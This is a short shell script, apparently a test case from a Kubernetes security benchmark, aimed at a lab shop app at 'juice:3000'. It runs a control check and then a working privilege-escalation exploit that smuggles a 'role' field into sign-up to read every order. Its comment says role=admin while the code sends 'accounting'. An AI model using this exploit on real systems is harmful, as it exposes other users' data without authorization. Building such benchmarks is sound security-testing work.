#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# Privilege escalation: registration accepts role=admin; the new admin reads every order.
set -eu
B=${BASE:-http://juice:3000}
R=$(head -c 6 /dev/urandom | od -An -tx1 | tr -d ' \n')
register() { curl -sS --max-time 10 -X POST "$B/api/Users" -H 'Content-Type: application/json' -d "$1" >/dev/null; }
login() { curl -sS --max-time 10 -X POST "$B/rest/user/login" -H 'Content-Type: application/json' -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
BASE_USER="{\"email\":\"ctl_$R@bench.test\",\"password\":\"Ctl${R}abc\",\"passwordRepeat\":\"Ctl${R}abc\",\"securityQuestion\":{\"id\":2},\"securityAnswer\":\"x\"}"
register "$BASE_USER"
CT=$(login "ctl_$R@bench.test" "Ctl${R}abc")
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/rest/order-history/orders" -H "Authorization: Bearer $CT")
[ "$CODE" = 403 ] || { echo "CONTROL_FAILED code=$CODE"; exit 2; }
echo 'CONTROL_OK'
register "{\"email\":\"adm_$R@bench.test\",\"password\":\"Adm${R}abc\",\"passwordRepeat\":\"Adm${R}abc\",\"role\":\"accounting\",\"securityQuestion\":{\"id\":2},\"securityAnswer\":\"x\"}"
AT=$(login "adm_$R@bench.test" "Adm${R}abc")
curl -sS --max-time 10 "$B/rest/order-history/orders" -H "Authorization: Bearer $AT"; echo